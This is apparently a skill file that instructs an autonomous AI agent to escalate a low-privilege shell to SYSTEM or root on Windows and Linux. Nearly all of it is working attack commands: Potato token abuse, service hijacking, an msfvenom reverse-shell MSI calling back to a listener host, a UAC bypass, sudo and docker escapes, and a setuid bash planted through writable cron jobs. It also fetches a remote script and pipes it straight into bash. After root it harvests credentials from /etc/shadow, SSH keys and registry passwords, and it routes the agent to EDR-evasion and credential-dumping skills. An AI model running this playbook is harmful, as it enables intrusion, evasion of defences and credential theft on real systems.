---
name: privilege-escalation
description: Escalate a low-privilege shell to SYSTEM/root on Windows and Linux. Load when a foothold exists but privilege is insufficient for the objective.
---
# SKILL: privilege-escalation
SCOPE: Local low-privilege shell → SYSTEM/root. Windows and Linux paths.
Load when a foothold exists but privilege is insufficient for the objective.

---
## DECISION TREE

  OS?
    Windows → § WINDOWS PRIVESC
    Linux   → § LINUX PRIVESC
  
  EDR/AV present?  YES → load opsec-stealth/SKILL.md FIRST, then return here.

---
## § WINDOWS PRIVILEGE ESCALATION

### Step 0 — Situational Awareness
  whoami /all            # User, groups, privileges
  systeminfo             # OS version, hotfixes
  net user /domain       # Domain user info
  ipconfig /all          # Network adapters
  netstat -ano           # Open connections

### Step 1 — Quick Wins (check in order)

1. **Token Impersonation (Potato family)** — most reliable on IIS/SQL service accounts
  # Check if SeImpersonatePrivilege or SeAssignPrimaryTokenPrivilege exists:
  whoami /priv | findstr /i "Impersonate\|AssignPrimary"
  # Exploit:
  # Upload PrintSpoofer, GodPotato, or SweetPotato to target, then:
  PrintSpoofer.exe -i -c "cmd /c whoami > C:\Windows\Temp\priv.txt"
  GodPotato.exe -cmd "cmd /c whoami"

2. **Unquoted Service Paths**
  wmic service get name,pathname,startmode | findstr /i "auto" | findstr /i /v "c:\windows"
  # If path has space and no quotes → place executable in truncated path

3. **Weak Service Permissions**
  sc qc {{SERVICE_NAME}}
  accesschk.exe -uwcqv "Everyone" * /accepteula 2>nul
  # If you can modify service binary path:
  sc config {{SERVICE_NAME}} binPath= "cmd /c net localgroup administrators {{USER}} /add"
  sc stop {{SERVICE_NAME}} && sc start {{SERVICE_NAME}}

4. **AlwaysInstallElevated** (MSI runs as SYSTEM)
  reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
  reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
  # If both = 1:
  msfvenom -p windows/x64/shell_reverse_tcp LHOST={{LHOST}} LPORT={{LPORT}} -f msi -o privesc.msi
  msiexec /quiet /qn /i privesc.msi

5. **Scheduled Task with Writable Script**
  schtasks /query /fo LIST /v | findstr /i "task\|run\|status\|user"
  # Find tasks running as SYSTEM with user-writable script path

6. **UAC Bypass** (if user is local admin but UAC blocks SYSTEM)
  # fodhelper.exe (Windows 10+):
  reg add HKCU\Software\Classes\ms-settings\Shell\Open\command /v DelegateExecute /d ""
  reg add HKCU\Software\Classes\ms-settings\Shell\Open\command /d "cmd.exe /c whoami > C:\temp\priv.txt"
  Start-Process C:\Windows\System32\fodhelper.exe

7. **DLL Hijacking**
  # Find missing DLLs:
  procmon.exe → filter: Result=NAME NOT FOUND AND Path contains .dll
  # Place malicious DLL in writable path that appears before System32

8. **Credential in Registry / Files**
  reg query HKLM /f password /t REG_SZ /s
  reg query HKCU /f password /t REG_SZ /s
  dir C:\Users\*\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\
  type C:\Windows\Panther\Unattend.xml 2>nul
  type C:\inetpub\wwwroot\web.config 2>nul | findstr /i "pass\|pwd\|secret"

### Automated Enumeration (use with caution under EDR)
  # WinPEAS — verbose but noisy:
  winPEASany.exe quiet notcolor 2>&1 | tee /tmp/winpeas.txt
  # PowerUp (less noisy):
  . .\PowerUp.ps1; Invoke-AllChecks

---
## § LINUX PRIVILEGE ESCALATION

### Step 1 — Quick Wins (check in order)

1. **sudo -l** — most common vector
  sudo -l                  # What can current user run as root?
  # If ANY binary → check gtfobins.github.io for escape
  sudo vim -c ':!/bin/bash'
  sudo python3 -c 'import os; os.system("/bin/bash")'
  sudo find . -exec /bin/bash \;

2. **SUID/SGID Binaries**
  find / -perm -4000 -type f 2>/dev/null | xargs ls -la
  # Cross-reference with gtfobins.github.io

3. **Writable Cron Jobs**
  cat /etc/crontab
  ls -la /etc/cron.d/ /etc/cron.daily/ /etc/cron.hourly/
  # Look for scripts run as root that are world-writable:
  ls -la <script_path>
  echo "chmod u+s /bin/bash" >> <writable_script>

4. **Capabilities**
  getcap -r / 2>/dev/null
  # cap_setuid+eip on python3 → /usr/bin/python3 -c "import os; os.setuid(0); os.system('/bin/bash')"

5. **Writable /etc/passwd or /etc/shadow**
  ls -la /etc/passwd /etc/shadow
  # If writable /etc/passwd: add root:x:0:0::/root:/bin/bash line with known hash

6. **Weak File Permissions on Sensitive Files**
  ls -la /etc/shadow /etc/sudoers /root/.ssh/authorized_keys 2>/dev/null

7. **Environment Variables / LD_PRELOAD**
  # If sudo preserves env (check sudo -l for "env_keep"):
  # Create malicious shared library → LD_PRELOAD=/tmp/evil.so sudo <allowed_command>

8. **Docker / LXC Group Escape**
  id | grep -i "docker\|lxc"
  # If in docker group:
  docker run -v /:/mnt --rm -it alpine chroot /mnt sh

9. **Kernel Exploits (last resort — noisy, risky)**
  uname -r   # Get kernel version → searchsploit "linux kernel $(uname -r | cut -d- -f1)"

### Automated Enumeration
  # LinPEAS (noisy):
  curl -sL https://github.com/peass-ng/PEASS-ng/releases/latest/download/linpeas.sh | bash
  # Or from container: copy via MCP

---
## CREDENTIAL HARVEST AFTER ROOT

  # Linux:
  cat /etc/shadow
  find / -name "*.conf" -exec grep -l "password\|passwd\|secret" {} \; 2>/dev/null
  find /home -name "id_rsa" -o -name ".bash_history" 2>/dev/null | xargs cat

  # Windows: load credential-access/SKILL.md for full dumping tree

---
## ROUTING
  Root/SYSTEM achieved → credential-access/SKILL.md (dump all creds)
  Domain domain seen   → active-directory/SKILL.md
  EDR present         → opsec-stealth/SKILL.md
  All paths blocked    → finding-qualification/SKILL.md (document access level)
